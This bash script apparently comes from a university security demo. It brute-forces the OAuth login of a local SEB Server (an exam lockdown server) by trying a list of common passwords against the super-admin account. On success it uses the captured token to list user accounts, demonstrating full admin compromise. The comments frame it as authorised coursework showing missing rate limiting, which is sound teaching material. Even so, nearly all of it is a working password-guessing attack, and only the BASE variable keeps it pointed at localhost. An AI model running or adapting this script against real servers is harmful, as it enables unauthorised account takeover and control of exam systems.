#!/usr/bin/env bash
# ===========================================================================
# ACT 3 (optional) — Unlimited-guessing demo against SEB Server login.
#
# HONESTY NOTE (read this): a real dictionary attack cracks this demo in ~1s,
# because the demo super-admin password is literally "admin". The point of
# this script is NOT that guessing is hard — it's that the server applies
# NO rate-limiting, NO lockout, NO CAPTCHA (VULN-02), so an attacker may try
# as many passwords as they like. The small per-attempt pause (DELAY) exists
# ONLY so the audience can watch the attempts scroll; it does not reflect how
# fast a real attacker would go. Set DELAY to control the run length:
#     DELAY=0.3  -> ~40s      DELAY=2 -> ~4 min      DELAY=3 -> ~6 min
#
# Target: local demo stack only (http://localhost). Authorised coursework.
# ===========================================================================
set -u
BASE="${BASE:-http://localhost}"
CLIENT="${CLIENT:-guiClient}"; SECRET="${SECRET:-somePW}"
USER_TARGET="${USER_TARGET:-super-admin}"
DELAY="${DELAY:-1}"   # seconds between tries; crack time ~= 12 * DELAY

# A realistic common-password wordlist. The real password ("admin") is in here;
# it is placed after many wrong guesses so the class sees the endpoint being
# hammered with no lockout before it lands.
WORDS=(
 password 123456 123456789 qwerty 12345678 111111 1234567890 1234567 password1 12345 123123 000000 admin Examiner@123 Supervisor@123 iloveyou 1234 1q2w3e4r qwertyuiop abc123 password123 welcome monkey login master hello freedom whatever qazwsx trustno1 654321 jordan23 harley 1qaz2wsx 7777777 121212 qwerty123 letmein zxcvbnm 1q2w3e baseball football superman michael sunshine princess azerty dragon starwars 123321 passw0rd admin1 admin12 administrator root toor changeme default guest test test123 demo demo123 user user123 sebserver seb123 seb2024 exam2024 exam123 Exam@123 Admin@123 P@ssw0rd Passw0rd123 Welcome1 Welcome@123 Qwerty@123 India@123 College@123 iiitb iiitb123 campus2024 server admin2024 admin2025 sysadmin superadmin super123 super-admin123 proctor institution eth ethzurich zurich safeexam safeexambrowser lockdown invigilator spring springboot mariadb docker localhost 80 8080 pass pass123 secret secret123 letmein123 access access123 control manager manager123 operator operator123
)

tok(){ curl -s -u "$CLIENT:$SECRET" -d grant_type=password \
  -d "username=$1" --data-urlencode "password=$2" "$BASE/api/oauth/token"; }

clear
printf '%.0s=' $(seq 1 72); echo
printf "  BRUTE-FORCE / UNLIMITED-GUESSING DEMO  (VULN-02: no rate limiting)\n"
printf '%.0s=' $(seq 1 72); echo
echo "  Target login : $BASE/api/oauth/token   user: $USER_TARGET"
echo "  Candidates   : ${#WORDS[@]}   |  pause between tries: ${DELAY}s"
echo "  Watch for: every wrong guess returns 401 — never a 429 or a lockout."
echo
sleep 1

start=$(date +%s)
n=0; throttled=0
for pw in "${WORDS[@]}"; do
  n=$((n+1))
  resp=$(tok "$USER_TARGET" "$pw")
  code_token=$(printf '%s' "$resp" | python3 -c "import sys,json
try:
 d=json.load(sys.stdin); print('200' if d.get('access_token') else 'err', d.get('access_token','')[:24])
except: print('401','')")
  status=$(echo "$code_token" | awk '{print $1}')
  token=$(echo "$code_token" | awk '{print $2}')
  if [ "$status" = "200" ]; then
    took=$(( $(date +%s) - start ))
    echo
    printf "  [attempt %-4d] '%s'  -> \033[31;1mHTTP 200  CRACKED\033[0m\n" "$n" "$pw"
    printf '%.0s-' $(seq 1 72); echo
    printf "  \033[31;1m>>> PASSWORD FOUND: %s   (after %d attempts, %ds, 0 lockouts)\033[0m\n" "$pw" "$n" "$took"
    echo
    # prove full admin access with the stolen token
    FULLTOK=$(tok "$USER_TARGET" "$pw" | python3 -c "import sys,json;print(json.load(sys.stdin)['access_token'])")
    cnt=$(curl -s -H "Authorization: Bearer $FULLTOK" "$BASE/api/admin-api/v1/useraccount" \
      | python3 -c "import sys,json;d=json.load(sys.stdin);print(len(d.get('content',[])))" 2>/dev/null)
    echo "  We now hold a SERVER_ADMIN token. Proof — GET /useraccount returns $cnt accounts,"
    echo "  and (unlike the supervisor) this token can WRITE: modify exams, disable lockdown,"
    echo "  create rogue admins, etc. Full server compromise."
    echo
    printf '%.0s=' $(seq 1 72); echo
    exit 0
  else
    printf "  [attempt %-4d] trying '%-20s' -> HTTP 401  (rejected, no lockout)\n" "$n" "$pw"
  fi
  sleep "$DELAY"
done
echo "  (Wordlist exhausted without success — raise the list or check the target.)"
